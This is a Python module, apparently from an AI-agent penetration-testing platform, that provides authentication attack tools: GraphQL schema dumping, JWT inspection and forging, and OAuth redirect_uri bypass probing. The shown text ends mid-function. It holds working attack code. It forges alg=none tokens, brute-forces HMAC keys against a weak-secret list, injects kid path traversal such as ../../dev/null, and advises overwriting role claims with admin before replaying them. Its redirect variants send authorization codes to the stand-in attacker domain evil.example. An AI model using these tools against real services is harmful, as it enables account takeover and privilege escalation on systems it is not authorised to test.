"""P12-A 认证授权感知工具：GraphQL / JWT / OAuth / JS 端点提取。

设计约定（与 ``web_tools.py`` / ``network_tools.py`` 一致）：

* 判定器全部是**纯函数**，不联网、可离线单测：
  ``decode_jwt`` / ``analyze_claims`` / ``judge_alg_none`` / ``judge_kid_traversal`` /
  ``judge_weak_hmac`` / ``analyze_authorize_params`` / ``classify_redirect_strictness`` /
  ``parse_introspection`` / ``extract_js_artifacts``。
* 网络包装统一走 ``_request``：调用前过 ``app.security.egress``，全部带超时，
  跳转不无限跟随（OAuth 探针 0 跳转，JS 抓取最多 ``MAX_REDIRECTS`` 跳）。
* 每个 handler 都返回 ``reason``——解释"为什么 confirmed/refuted"，禁止只给布尔。
* 无全局状态、不落盘、不 import ``app.agents.*``。

导出 ``AUTHZ_TOOL_SCHEMAS``（OpenAI function schema list）与 ``AUTHZ_HANDLERS``
（``dict[name, handler]``），handler 签名
``async def h(args: dict, user_id: int = 0, task_id: str = "") -> dict``，
异常一律转成 ``{"ok": False, "error": ..., "reason": ...}`` 不外抛。
"""
from __future__ import annotations

import base64
import binascii
import hashlib
import hmac
import json
import re
import time
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

import httpx

from app.security.egress import EgressBlocked, check_egress

TIMEOUT = 12.0
JS_TIMEOUT = 20.0
MAX_JS_BYTES = 500 * 1024
MAX_REDIRECTS = 5
MAX_LIST = 120
# 攻击域一律用保留 TLD，避免探针真的打到外部服务（与 web_tools.EVIL_ORIGIN 同口径）
EVIL_DOMAIN = "evil.example"
USER_AGENT = "AIAS/1.0 (P12-A authz)"

# ---------------------------------------------------------------------------
# 网络层：egress + 超时 + 跳转上限
# ---------------------------------------------------------------------------


def _guard(url: str) -> str:
    """校验 URL 并过 egress 策略，返回补全 scheme 后的 URL。"""
    raw = str(url or "").strip()
    if not raw:
        raise ValueError("empty url")
    candidate = raw if "://" in raw else "http://" + raw
    parsed = urlsplit(candidate)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        raise ValueError(f"url must be http(s): {raw}")
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    try:
        check_egress(parsed.hostname, port)
    except EgressBlocked as exc:
        raise PermissionError(str(exc)) from exc
    return candidate


def _headers(raw, *, json_content: bool = False) -> dict[str, str]:
    """透传调用方 headers，只补默认值（不覆盖已有键，大小写不敏感）。"""
    out: dict[str, str] = {}
    if isinstance(raw, dict):
        for key, value in raw.items():
            if key is None or value is None:
                continue
            out[str(key)] = str(value)
    low = {k.lower() for k in out}
    if "user-agent" not in low:
        out["User-Agent"] = USER_AGENT
    if json_content:
        if "content-type" not in low:
            out["Content-Type"] = "application/json"
        if "accept" not in low:
            out["Accept"] = "application/json"
    return out


async def _request(method: str, url: str, *, headers: dict | None = None,
                   json_body: dict | None = None, timeout: float = TIMEOUT,
                   follow: bool = False) -> httpx.Response:
    target = _guard(url)
    async with httpx.AsyncClient(trust_env=False, timeout=timeout, follow_redirects=follow,
                                 max_redirects=MAX_REDIRECTS) as client:
        return await client.request(method, target, headers=headers or {}, json=json_body)


def _safe_json(resp: httpx.Response) -> dict | None:
    try:
        obj = resp.json()
    except (ValueError, UnicodeDecodeError):
        return None
    return obj if isinstance(obj, dict) else None


def _short(value, limit: int = 160) -> str:
    text = str(value if value is not None else "")
    return text if len(text) <= limit else text[:limit] + "…"


def _with_param(url: str, name: str, value: str) -> str:
    """替换/追加 query 参数（保留其他参数原始顺序，去掉重复的旧值）。"""
    parts = urlsplit(url)
    pairs = [(k, v) for k, v in parse_qsl(parts.query, keep_blank_values=True) if k != name]
    if value is not None:
        pairs.append((name, str(value)))
    return urlunsplit((parts.scheme, parts.netloc, parts.path,
                       urlencode(pairs, doseq=True), parts.fragment))


def _with_variant(url: str, variant) -> str:
    value = str(variant or "").strip()
    return _with_param(url, "variant", value) if value else url


# ---------------------------------------------------------------------------
# GraphQL
# ---------------------------------------------------------------------------

INTROSPECTION_QUERY = """query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types { ...FullType }
  }
}
fragment FullType on __Type {
  kind
  name
  fields(includeDeprecated: true) {
    name
    args { name }
    type { kind name ofType { kind name ofType { kind name } } }
  }
  inputFields { name }
  enumValues(includeDeprecated: true) { name }
  possibleTypes { name }
}
"""

# introspection 被关时的半盲探测：只问 Query 的字段名，很多实现只拦了 __schema
HALF_PROBE_QUERY = '{ __type(name: "Query") { name fields { name } } }'

# mutation 危险分级：先命中先归类（privilege 优先，其次 secret / destructive / write）
DANGER_RULES = (
    ("privilege", re.compile(r"(role|permission|privilege|admin|grant|promote|impersonat|scope)", re.I),
     "权限类 mutation：可直接改角色/授权，配合自注册账号即成为提权链起点"),
    ("secret", re.compile(r"(token|secret|key|password|passwd|credential|apikey|api_key|session)", re.I),
     "密钥类 mutation：可能签发/轮换 token 或写密钥，泄露后可持久化"),
    ("destructive", re.compile(r"(delete|remove|destroy|drop|purge|revoke|wipe|reset|ban)", re.I),
     "破坏性 mutation：删除/重置类操作，误用即数据损失"),
    ("write", re.compile(r"(update|set|change|modify|edit|patch|approve|activate|transfer"
                         r"|withdraw|disable|enable|flag)", re.I),
     "写操作 mutation：可篡改业务状态（金额/标志位/开关）"),
)
SENSITIVE_QUERY_RE = re.compile(r"(admin|role|token|secret|key|flag|internal|debug|config|credential)", re.I)


def parse_introspection(payload: dict) -> dict:
    """从 introspection 响应里抽 types / queries / mutations / subscriptions。"""
    body = payload if isinstance(payload, dict) else {}
    data = body.get("data") if isinstance(body.get("data"), dict) else {}
    schema = data.get("__schema") if isinstance(data.get("__schema"), dict) else {}
    types = schema.get("types") if isinstance(schema.get("types"), list) else []
    names = [str(t.get("name")) for t in types if isinstance(t, dict) and t.get("name")]

    def type_name(key: str, fallback: str) -> str:
        node = schema.get(key)
        if isinstance(node, dict) and node.get("name"):
            return str(node["name"])
        return fallback

    query_type = type_name("queryType", "Query")
    mutation_type = type_name("mutationType", "Mutation")
    subscription_type = type_name("subscriptionType", "")

    def fields_of(name: str) -> list[dict]:
        if not name:
            return []
        for item in types:
            if not isinstance(item, dict) or item.get("name") != name:
                continue
            out = []
            for field in item.get("fields") or []:
                if not isinstance(field, dict) or not field.get("name"):
                    continue
                args = [str(a.get("name")) for a in (field.get("args") or [])
                        if isinstance(a, dict) and a.get("name")]
                out.append({"name": str(field["name"]), "args": args})
            return out
        return []

    return {
        "types_count": len(names),
        "types": names[:MAX_LIST],
        "query_type": query_type,
        "mutation_type": mutation_type if fields_of(mutation_type) else "",
        "subscription_type": subscription_type if fields_of(subscription_type) else "",
        "queries": fields_of(query_type),
        "mutations": fields_of(mutation_type),
        "subscriptions": fields_of(subscription_type),
    }


def judge_dangerous_fields(mutations: list[dict]) -> list[dict]:
    """标出 mutation 里的 delete/update/role/flag/token 类危险字段。"""
    out = []
    for field in mutations or []:
        name = str(field.get("name") or "")
        if not name:
            continue
        for category, pattern, reason in DANGER_RULES:
            if pattern.search(name):
                out.append({"name": name, "category": category,
                            "args": list(field.get("args") or []),
                            "reason": f"{reason}（命中 {pattern.pattern}）"})
                break
    return out[:MAX_LIST]


def sensitive_queries(queries: list[dict]) -> list[str]:
    hits = []
    for field in queries or []:
        name = str(field.get("name") or "")
        if name and SENSITIVE_QUERY_RE.search(name):
            hits.append(name)
    return hits[:MAX_LIST]


def _graphql_errors(body: dict) -> list[str]:
    errors = body.get("errors") if isinstance(body, dict) else None
    out: list[str] = []
    for item in errors or []:
        if isinstance(item, dict):
            msg = _short(item.get("message") or "", 200).strip()
            if msg:
                out.append(msg)
        elif isinstance(item, str) and item.strip():
            out.append(_short(item, 200))
    return out[:5]


async def _half_blind_probe(url: str, headers: dict) -> tuple[list[dict], str]:
    """introspection 关闭时的半盲探测：只问 Query 字段名。"""
    try:
        resp = await _request("POST", url, headers=headers,
                              json_body={"query": HALF_PROBE_QUERY})
    except (ValueError, PermissionError, httpx.HTTPError) as exc:
        return [], f"__type 半盲探测请求失败：{type(exc).__name__}: {_short(exc)}"
    body = _safe_json(resp)
    if body is None:
        return [], f"__type 半盲探测返回非 JSON（HTTP {resp.status_code}）"
    node = (body.get("data") or {}).get("__type") if isinstance(body.get("data"), dict) else None
    if not isinstance(node, dict):
        errs = _graphql_errors(body)
        detail = f"errors={errs}" if errs else "无 data.__type"
        return [], f"__type 半盲探测失败（{detail}）：introspection 与字段枚举都被禁"
    fields = [{"name": str(f.get("name")), "args": [str(a.get("name")) for a in (f.get("args") or [])
                                                    if isinstance(a, dict) and a.get("name")]}
              for f in (node.get("fields") or []) if isinstance(f, dict) and f.get("name")]
    return fields, f"__type 半盲探测成功：仅凭 Query 字段枚举得到 {len(fields)} 个字段"


async def graphql_schema_dump(args: dict, user_id: int = 0, task_id: str = "") -> dict:
    url = str(args.get("url") or "").strip()
    if not url:
        return {"ok": False, "error": "url required", "reason": "缺少 GraphQL 端点 url，无法发 introspection"}
    headers = _headers(args.get("headers"), json_content=True)
    target = _with_variant(url, args.get("variant"))
    try:
        resp = await _request("POST", target, headers=headers,
                              json_body={"query": INTROSPECTION_QUERY})
    except (ValueError, PermissionError, httpx.HTTPError) as exc:
        return {"ok": False, "error": f"{type(exc).__name__}: {_short(exc)}",
                "introspection_enabled": False,
                "reason": f"introspection 请求未完成（{type(exc).__name__}），无法判定是否开启"}

    body = _safe_json(resp)
    if body is None:
        return {"ok": False, "error": "response is not JSON", "status": resp.status_code,
                "introspection_enabled": False,
                "reason": f"HTTP {resp.status_code} 响应不是 JSON：可能不是 GraphQL 端点，或被 WAF/网关拦截"}

    parsed = parse_introspection(body)
    errors = _graphql_errors(body)
    enabled = parsed["types_count"] > 0
    dangerous = judge_dangerous_fields(parsed["mutations"])
    out = {
        "ok": True,
        "url": target,
        "status": resp.status_code,
        "introspection_enabled": enabled,
        "types_count": parsed["types_count"],
        "types": parsed["types"],
        "queries": [f["name"] for f in parsed["queries"]][:MAX_LIST],
        "mutations": [f["name"] for f in parsed["mutations"]][:MAX_LIST],
        "subscriptions": [f["name"] for f in parsed["subscriptions"]][:MAX_LIST],
        "dangerous_fields": dangerous,
        "sensitive_queries": sensitive_queries(parsed["queries"]),
        "errors": errors,
        "probe": {"half_blind": False, "query": ""},
        "risk_level": "high" if dangerous else ("medium" if enabled else "low"),
    }
    if enabled:
        parts = [f"introspection 开启：HTTP {resp.status_code} 返回 {parsed['types_count']} 个类型、"
                 f"{len(parsed['queries'])} 个 query、{len(parsed['mutations'])} 个 mutation"]
        if dangerous:
            names = ", ".join(item["name"] for item in dangerous[:6])
            parts.append(f"危险 mutation {len(dangerous)} 个（{names}）：可直接枚举入参并构造删除/提权请求")
        if parsed["subscriptions"]:
            parts.append(f"另有 {len(parsed['subscriptions'])} 个 subscription，可尝试订阅型数据外带")
        parts.append("判据：data.__schema.types 非空即视为 introspection 真实开启")
        out["reason"] = "；".join(parts)
        return out

    fields, probe_reason = await _half_blind_probe(target, headers)
    if fields:
        out["probe"] = {"half_blind": True, "query": HALF_PROBE_QUERY}
        out["queries"] = [f["name"] for f in fields][:MAX_LIST]
        out["queries_count"] = len(fields)
        out["sensitive_queries"] = sensitive_queries(fields)
        out["risk_level"] = "medium"
    detail = f"errors={errors}" if errors else "data.__schema 缺失"
    out["reason"] = (f"introspection 关闭（{detail}）；{probe_reason}"
                     + ("：属于半盲泄漏，仍可逐字段枚举 schema" if fields
                        else "：只能靠报错/词表猜测字段"))
    return out


# ---------------------------------------------------------------------------
# JWT
# ---------------------------------------------------------------------------

HMAC_ALGS = {
    "HS256": hashlib.sha256,
    "HS384": hashlib.sha384,
    "HS512": hashlib.sha512,
}

# 20–40 条常见弱密钥（jwt_tool / hashcat 榜单里最常命中的一小撮）
WEAK_SECRETS = (
    "secret", "secret_key", "secretkey", "secret-key", "mysecret", "my-secret",
    "supersecret", "super-secret", "s3cr3t", "password", "passwd", "123456",
    "1234567890", "12345678", "admin", "administrator", "root",
    "changeme", "change-me", "letmein", "qwerty", "test", "testing",
    "dev", "development", "prod", "production", "staging",
    "jwt", "jwtsecret", "jwt_secret", "jwt-secret", "jsonwebtoken",
    "key", "private", "app", "application", "api", "apisecret", "api_secret",
    "token", "auth", "session", "aias", "demo",
)

JKU_CLAIMS = ("jku", "x5u", "jwk", "x5c", "x5t")

PRIVILEGE_CLAIMS = (
    "role", "roles", "role_id", "scope", "scopes", "is_admin", "isadmin", "admin",
    "level", "user_type", "usertype", "privilege", "privileges",
    "permission", "permissions", "groups", "group", "authorities", "authority",
)
PRIVILEGED_VALUES = ("admin", "administrator", "root", "superuser", "super",
                     "staff", "internal", "owner", "manage", "all", "*")

TRAVERSAL_PAT = re.compile(r"(^\.\.)|(\.\./)|(\.\.\\)|(%2e%2e)|(%2f)|(^/)|(^[a-zA-Z]:[\\/])", re.I)


def _b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def _b64url_decode(segment: str) -> bytes | None:
    text = str(segment or "").strip()
    if not text:
        return b""
    padded = text + "=" * (-len(text) % 4)
    try:
        return base64.urlsafe_b64decode(padded.encode("ascii"))
    except (ValueError, TypeError, binascii.Error):
        return None


def _json_dict(raw: bytes | None) -> dict | None:
    if raw is None:
        return None
    try:
        obj = json.loads(raw.decode("utf-8"))
    except (UnicodeDecodeError, ValueError):
        return None
    return obj if isinstance(obj, dict) else None


def decode_jwt(token: str) -> dict:
    """拆解 JWT（**不验签**）。返回 {header, payload, signature, signing_input, malformed, reason}。"""
    raw = str(token or "").strip()
    if raw.lower().startswith("bearer "):
        raw = raw[7:].strip()
    parts = raw.split(".")
    out = {"raw": raw, "segment_count": len(parts), "header": None, "payload": None,
           "signature": "", "signing_input": "", "malformed": False, "reason": ""}
    if len(parts) < 2:
        out.update({"malformed": True,
                    "reason": f"token 只有 {len(parts)} 段，不是 a.b[.c] 结构"})
        return out
    header = _json_dict(_b64url_decode(parts[0]))
    if header is None:
        out.update({"malformed": True, "reason": "header 段不是 base64url(JSON)"})
        return out
    payload = _json_dict(_b64url_decode(parts[1]))
    out["header"] = header
    out["payload"] = payload if payload is not None else {}
    out["signature"] = parts[2] if len(parts) >= 3 else ""
    out["signing_input"] = f"{parts[0]}.{parts[1]}"
    if payload is None:
        out["reason"] = "payload 段不是 base64url(JSON)，按空 claims 处理"
    elif len(parts) != 3:
        out["reason"] = f"token 有 {len(parts)} 段，签名段缺失"
    return out


def analyze_claims(header: dict, payload: dict, *, now: float | None = None) -> list[dict]:
    """claims 风险清单（每条带 reason）。"""
    now = time.time() if now is None else now
    header = header if isinstance(header, dict) else {}
    payload = payload if isinstance(payload, dict) else {}
    findings: list[dict] = []

    def add(claim: str, severity: str, reason: str) -> None:
        findings.append({"claim": claim, "severity": severity, "reason": reason})

    if "exp" not in payload:
        add("exp", "medium", "claims 无 exp：token 永不过期，一旦泄露可长期复用（服务端也无法做过期校验）")
    else:
        try:
            exp = float(payload.get("exp"))
        except (TypeError, ValueError):
            exp = None
        if exp is None:
            add("exp", "low", "exp 不是数值：服务端解析行为不确定，可能被当作无过期")
        elif exp < now:
            add("exp", "low", "token 已过期（本地时钟判定）；若服务端不校验 exp 仍可重放")
        elif exp - now > 30 * 86400:
            add("exp", "medium", f"有效期仍剩 {int((exp - now) / 86400)} 天（>30 天）：泄露窗口过大")
    if "aud" not in payload:
        add("aud", "low", "claims 无 aud：同一签名密钥可跨服务（API/管理面）复用，横向复用风险")
    if "iss" not in payload:
        add("iss", "low", "claims 无 iss：无法校验签发方，多租户下易混淆")
    if "iat" not in payload and "nbf" not in payload:
        add("iat/nbf", "low", "既无 iat 也无 nbf：无法做短期泄露窗口/生效时间判定")

    for key in header:
        if str(key).lower() in JKU_CLAIMS:
            add(str(key), "high",
                f"header.{key}={_short(header[key], 80)}：外部密钥引用由客户端控制，改成攻击者 JWKS 即可让服务端用我的公钥验签")
        elif str(key).lower() == "kid":
            add("kid", "info",
                f"header.kid={_short(header[key], 80)}：kid 由客户端控制，是路径穿越/注入的入口（见 kid_traversal 判定）")

    for key, value in payload.items():
        low = str(key).lower()
        if low not in PRIVILEGE_CLAIMS:
            continue
        if isinstance(value, (str, int, float, bool)):
            flat = value
        else:
            flat = json.dumps(value, ensure_ascii=False)
        text = str(flat).lower()
        privileged = any(token in text for token in PRIVILEGED_VALUES)
        add(str(key), "high" if privileged else "low",
            f"权限类声明 {key}={_short(flat, 60)}："
            + ("取值含 admin/root 等特权词，若服务端直接信任该 claim 即为越权面"
               if privileged else "存在但取值未见特权词：越权面取决于服务端是否信任客户端 claim"))
    return findings


def judge_alg_none(header: dict, signature: str, segment_count: int) -> dict:
    alg = str((header or {}).get("alg") or "")
    sig = str(signature or "")
    if alg.lower() == "none" or alg == "":
        if not sig:
            return {"verdict": "confirmed",
                    "reason": "header.alg='none' 且签名段为空：token 未签名，claims 可任意改写；"
                              "服务端只要不强制算法白名单就会接受（用 jwt_forge 产出后重放验证）"}
        return {"verdict": "confirmed",
                "reason": f"header.alg='none' 但带 {len(sig)} 字符签名段：alg 混淆候选，"
                          "服务端若按 header.alg 选校验器并跳过验签则被接受"}
    if not sig:
        return {"verdict": "confirmed",
                "reason": f"header.alg={alg!r} 但签名段为空（token 只有 {segment_count} 段）："
                          "与 alg=none 等价，未签名 token 直接被递交给服务端"}
    return {"verdict": "refuted",
            "reason": f"header.alg={alg!r} 且签名段非空（{len(sig)} 字符）：token 声明了签名算法，"
                      "alg=none 不成立（alg 混淆需配合公钥/密钥材料再验）"}


def judge_kid_traversal(header: dict) -> dict:
    header = header if isinstance(header, dict) else {}
    if "kid" not in header:
        return {"verdict": "unknown",
                "reason": "header 无 kid：kid 路径穿越不适用（可用 jwt_forge 注入 kid 后再探测）"}
    kid = str(header.get("kid") or "")
    if TRAVERSAL_PAT.search(kid):
        return {"verdict": "confirmed",
                "reason": f"header.kid={_short(kid, 80)!r} 含路径穿越/绝对路径特征："
                          "若服务端按 kid 拼路径读密钥文件，可控读任意文件内容当 HMAC 密钥"
                          "（如 ../../dev/null → 空密钥，签名可离线复现）"}
    if "http://" in kid.lower() or "https://" in kid.lower():
        return {"verdict": "confirmed",
                "reason": f"header.kid={_short(kid, 80)!r} 是 URL：服务端可能按 kid 远程取 JWKS/密钥，"
                          "指向自建主机即可完全控制验签密钥"}
    return {"verdict": "refuted",
            "reason": f"header.kid={_short(kid, 40)!r} 是普通标识符：未见 ../、绝对路径或 URL，"
                      "kid 注入不成立"}


def judge_weak_hmac(header: dict, signing_input: str, signature: str,
                    extra_secrets=()) -> dict:
    alg = str((header or {}).get("alg") or "").upper()
    if alg not in HMAC_ALGS:
        return {"verdict": "unknown",
                "reason": f"alg={alg or '缺失'} 非 HMAC 家族（HS256/384/512），弱密钥字典不适用；"
                          "非对称算法需要公钥或私钥才能重签"}
    if not signature:
        return {"verdict": "unknown", "reason": "签名段为空（alg=none 形态），不需要密钥即可伪造"}
    digestmod = HMAC_ALGS[alg]
    expected = _b64url_decode(signature) or b""
    candidates: list[str] = []
    for item in tuple(extra_secrets or ()) + WEAK_SECRETS:
        text = str(item)
        if text not in candidates:
            candidates.append(text)
    tried = 0
    for secret in candidates:
        tried += 1
        mac = hmac.new(secret.encode("utf-8"), str(signing_input).encode("ascii"), digestmod).digest()
        if hmac.compare_digest(mac, expected):
            return {"verdict": "confirmed",
                    "reason": f"用字典密钥 {secret!r} 计算的 {alg} 签名与 token 签名逐字节一致："
                              "签名密钥可预测，可离线伪造任意 claims（无需再爆破）",
                    "secret": secret, "tried": tried}
    return {"verdict": "refuted",
            "reason": f"{alg} 签名与 {tried} 条常见弱密钥均不匹配：不在字典内（不匹配≠安全，"
                      "只说明未命中已知弱密钥，需要更大字典或泄露的密钥材料）",
            "tried": tried}


def _token_verdict(alg_none: dict, kid_traversal: dict, weak_hmac: dict,
                   claim_risks: list[dict]) -> str:
    confirmed = {name for name, item in
                 (("alg_none", alg_none), ("kid_traversal", kid_traversal), ("weak_hmac", weak_hmac))
                 if item.get("verdict") == "confirmed"}
    if confirmed & {"alg_none", "weak_hmac"}:
        return "critical"
    if "kid_traversal" in confirmed:
        return "high"
    if any(item.get("severity") == "high" for item in claim_risks):
        return "high"
    if any(item.get("severity") == "medium" for item in claim_risks):
        return "medium"
    return "low"


async def jwt_inspect(args: dict, user_id: int = 0, task_id: str = "") -> dict:
    token = str(args.get("token") or "").strip()
    if not token:
        return {"ok": False, "error": "token required", "reason": "缺少 token，无法解析 JWT"}
    info = decode_jwt(token)
    if info["malformed"]:
        return {"ok": False, "error": info["reason"], "reason": f"JWT 解析失败：{info['reason']}"}
    header = info["header"] or {}
    payload = info["payload"] or {}
    claim_risks = analyze_claims(header, payload)
    alg_none = judge_alg_none(header, info["signature"], info["segment_count"])
    kid_traversal = judge_kid_traversal(header)
    weak_hmac = judge_weak_hmac(header, info["signing_input"], info["signature"])
    verdict = _token_verdict(alg_none, kid_traversal, weak_hmac, claim_risks)

    try:
        exp = float(payload.get("exp")) if payload.get("exp") is not None else None
    except (TypeError, ValueError):
        exp = None
    claims_summary = {
        "has_exp": "exp" in payload, "exp": payload.get("exp"),
        "expired": bool(exp is not None and exp < time.time()),
        "has_aud": "aud" in payload, "aud": payload.get("aud"),
        "has_iss": "iss" in payload, "iss": payload.get("iss"),
        "has_nbf": "nbf" in payload, "has_iat": "iat" in payload,
        "privilege_claims": [k for k in payload if str(k).lower() in PRIVILEGE_CLAIMS],
        "header_claims": sorted(str(k) for k in header),
    }
    reasons = [f"alg={header.get('alg')!r}、签名段 {len(info['signature'])} 字符",
               f"alg_none={alg_none['verdict']}（{alg_none['reason']}）"]
    if kid_traversal["verdict"] != "refuted":
        reasons.append(f"kid_traversal={kid_traversal['verdict']}（{kid_traversal['reason']}）")
    reasons.append(f"weak_hmac={weak_hmac['verdict']}（{weak_hmac['reason']}）")
    if claim_risks:
        top = ", ".join(item["claim"] for item in claim_risks[:5])
        reasons.append(f"{len(claim_risks)} 条 claims 风险（{top}）")

    hints: list[str] = []
    kid = header.get("kid")
    if kid_traversal["verdict"] == "confirmed":
        hints.append(f"先按 kid 取密钥（GET /jwks/{_short(kid, 60)} 之类接口），拿到文件内容后用 "
                     "jwt_forge secret=<文件内容> 重签")
    elif kid is not None:
        hints.append("service 若按 kid 选密钥文件：用 jwt_forge kid=../../dev/null（空密钥）或 "
                     "kid=../../<secret 路径> 重签后重放")
    if alg_none["verdict"] == "refuted":
        hints.append("用 jwt_forge alg=none 去掉签名后重放同一接口，验证服务端是否强制算法白名单")
    if weak_hmac["verdict"] == "refuted":
        hints.append("弱密钥未命中：优先走 kid 路径/泄露的密钥材料，再把 secret 传回 jwt_forge")
    if claims_summary["privilege_claims"]:
        hints.append(f"覆盖 {', '.join(claims_summary['privilege_claims'][:3])} 为 admin/root 后重放，"
                     "验证服务端是否信任客户端 claim")
    return {
        "ok": True,
        "token_length": len(info["raw"]),
        "header": header,
        "payload": payload,
        "alg": header.get("alg"),
        "signature_len": len(info["signature"]),
        "segment_count": info["segment_count"],
        "claims": claims_summary,
        "claim_risks": claim_risks,
        "alg_none": alg_none,
        "kid_traversal": kid_traversal,
        "weak_hmac": weak_hmac,
        "hints": hints,
        "verdict": verdict,
        "risk_level": verdict,
        "reason": "；".join(reasons),
    }


def _as_claims(value) -> dict:
    if value is None:
        return {}
    if isinstance(value, dict):
        return dict(value)
    if isinstance(value, str):
        text = value.strip()
        if not text:
            return {}
        parsed = json.loads(text)
        if not isinstance(parsed, dict):
            raise ValueError("claims must be a JSON object")
        return parsed
    raise ValueError("claims must be an object or JSON object string")


async def jwt_forge(args: dict, user_id: int = 0, task_id: str = "") -> dict:
    token = str(args.get("token") or "").strip()
    try:
        overrides = _as_claims(args.get("claims"))
    except ValueError as exc:
        return {"ok": False, "error": f"claims: {exc}", "reason": "claims 不是合法 JSON 对象，未生成 token"}

    base_header: dict = {}
    base_payload: dict = {}
    if token:
        info = decode_jwt(token)
        if info["malformed"]:
            return {"ok": False, "error": info["reason"],
                    "reason": f"基线 token 解析失败：{info['reason']}"}
        base_header = dict(info["header"] or {})
        base_payload = dict(info["payload"] or {})

    header = dict(base_header)
    header.setdefault("typ", "JWT")
    requested_alg = str(args.get("alg") or "").strip()
    if requested_alg:
        header["alg"] = requested_alg
    elif not header.get("alg"):
        # 无算法、无 secret 时按最常用的绕过形态产出未签名 token；给了 secret 则默认 HS256
        header["alg"] = "HS256" if args.get("secret") is not None else "none"
    kid = args.get("kid")
    kid_injected = kid is not None and str(kid) != ""
    if kid_injected:
        header["kid"] = str(kid)

    payload = {**base_payload, **overrides}
    alg = str(header.get("alg") or "HS256")
    header_json = json.dumps(header, separators=(",", ":"), ensure_ascii=False)
    payload_json = json.dumps(payload, separators=(",", ":"), ensure_ascii=False)
    signing_input = f"{_b64url_encode(header_json.encode('utf-8'))}." \
                    f"{_b64url_encode(payload_json.encode('utf-8'))}"

    notes: list[str] = []
    if alg.lower() == "none" or alg == "":
        header["alg"] = "none"
        header_json = json.dumps(header, separators=(",", ":"), ensure_ascii=False)
        signing_input = f"{_b64url_encode(header_json.encode('utf-8'))}." \
                        f"{_b64url_encode(payload_json.encode('utf-8'))}"
        token_out = signing_input + "."
        notes.append("alg=none：header.alg 置 none、签名段留空，服务端若不做算法白名单即接受任意 claims")
    elif alg.upper() in HMAC_ALGS:
        secret = args.get("secret")
        if secret is None:
            return {"ok": False, "token": "", "header": header, "payload": payload,
                    "error": "secret required",
                    "reason": f"alg={alg} 需要 secret 才能重签（想空密钥用 secret=\"\"，想免签用 alg=none）"}
        digest = hmac.new(str(secret).encode("utf-8"), signing_input.encode("ascii"),
                          HMAC_ALGS[alg.upper()]).digest()
        token_out = f"{signing_input}.{_b64url_encode(digest)}"
        notes.append(f"{alg} 用 secret={_short(secret, 32)!r} 重签：签名自洽，服务端用同一密钥校验即接受"
                     + ("（空密钥：配合 kid 指向 /dev/null 的空文件内容）" if str(secret) == "" else ""))
    else:
        return {"ok": False, "token": "", "header": header, "payload": payload,
                "error": "unsupported alg",
                "reason": f"alg={alg!r} 不在支持范围：只做 alg=none 与 HS256/384/512（RS/ES 需要私钥）"}

    if kid_injected:
        notes.append(f"header.kid={str(kid)!r} 已注入：若服务端按 kid 拼路径取密钥，"
                     "指向 ../../dev/null 时密钥为空文件内容")
    if overrides:
        notes.append(f"覆盖 {len(overrides)} 个 claim（{', '.join(list(overrides)[:6])}）")
    if not token and not overrides:
        notes.append("未给基线 token 与 claims：产出的是模板 token，需自行补 claims")
    return {"ok": True, "token": token_out, "header": header, "payload": payload,
            "alg": header.get("alg"), "signature_len": len(token_out.split(".")[-1]),
            "reason": "；".join(notes)}


# ---------------------------------------------------------------------------
# OAuth / OIDC
# ---------------------------------------------------------------------------

REDIRECT_VARIANTS = (
    ("original", "原值：确认 client 注册的准确回调是否被接受（基线）"),
    ("suffix", "加后缀 .evil.example：命中 startswith/前缀白名单的典型绕过"),
    ("userinfo_at", "userinfo@ 混淆：命中子串校验，但真实 host 已是 evil.example"),
    ("path_traversal", "../ 插入：命中规范化之前的前缀校验"),
    ("subdomain_prefix", "子域名前缀：命中 endswith/contains 型白名单"),
    ("full_replace", "完全替换 host：白名单为空/通配时直接交出 code"),
)


def build_redirect_variants(redirect_uri: str) -> list[dict]:
    """由原 redirect_uri 派生 6 个探测变体（全部指向 EVIL_DOMAIN 或其后缀）。"""
    raw = str(redirect_uri or "").strip()
    if not raw:
        return []
    if "://" not in raw:
        raw = "http://" + raw
    parts = urlsplit(raw)
    scheme = parts.scheme or "https"
    host = parts.hostname or "target.invalid"
    port = f":{parts.port}" if parts.port else ""
    origin = f"{scheme}://{host}{port}"
    path = parts.path or "/"
    query = f"?{parts.query}" if parts.query else ""
    tail = f"{path}{query}"
    urls = {
        "original": raw,
        "suffix": f"{raw}.{EVIL_DOMAIN}",
        "userinfo_at": f"{scheme}://{host}{port}@{EVIL_DOMAIN}{tail}",
        "path_traversal": f"{origin}/../{EVIL_DOMAIN}{tail}",
        "subdomain_prefix": f"{scheme}://{EVIL_DOMAIN}.{host}{port}{tail}",
        "full_replace": f"{scheme}://{EVIL_DOMAIN}{tail}",
    }
    return [{"variant": name, "url": urls[name], "reason": why}
            for name, why in REDIRECT_VARIANTS]


def _same_host(url: str, other: str) -> bool:
    try:
        left, right = urlsplit(str(url or "")), urlsplit(str(other or ""))
    except ValueError:
        return False
    if not left.hostname or not right.hostname:
        return False
    return (left.hostname.lower() == right.hostname.lower()
            and (left.port or 0) == (right.port or 0))


def judge_redirect(variant: str, status: int, location: str, *,
                   original_uri: str = "") -> dict:
    """判定单个 redirect_uri 变体是否被服务端采信。

    ``accepted`` 统一表示"服务端按我传入的 redirect_uri 发出了跳转"：
    * ``original`` 变体被采信 = 跳回原始回调（基线可用，变体差异才有意义）；
    * 其他变体被采信 = 跳向 ``EVIL_DOMAIN``（真实绕过）。
    """
    loc = str(location or "")
    evil = EVIL_DOMAIN in loc.lower()
    try:
        code = int(status or 0)
    except (TypeError, ValueError):
        code = 0
    is_redirect = 300 <= code < 400
    if variant == "original":
        honored = is_redirect and _same_host(loc, original_uri)
        reason = (f"{code} Location 与原始 redirect_uri 同源：基线可用（该回调已注册，变体差异才有意义）"
                  if honored else
                  f"{code} 未跳回原始 redirect_uri（Location={_short(loc, 120)!r}）：基线不可用，"
                  "严格性结论只能算弱判定")
        return {"variant": variant, "status": code, "location": _short(loc, 300),
                "accepted": honored, "reason": reason}
    accepted = bool(evil) and (is_redirect or code == 200)
    if accepted and is_redirect:
        reason = f"{code} Location 指向 {EVIL_DOMAIN}：服务端采信了被改写的 redirect_uri，授权码会被送到攻击域"
    elif accepted:
        reason = f"{code} 响应里出现 {EVIL_DOMAIN}：redirect_uri 未被校验（内联/自动跳转），code 可被外带"
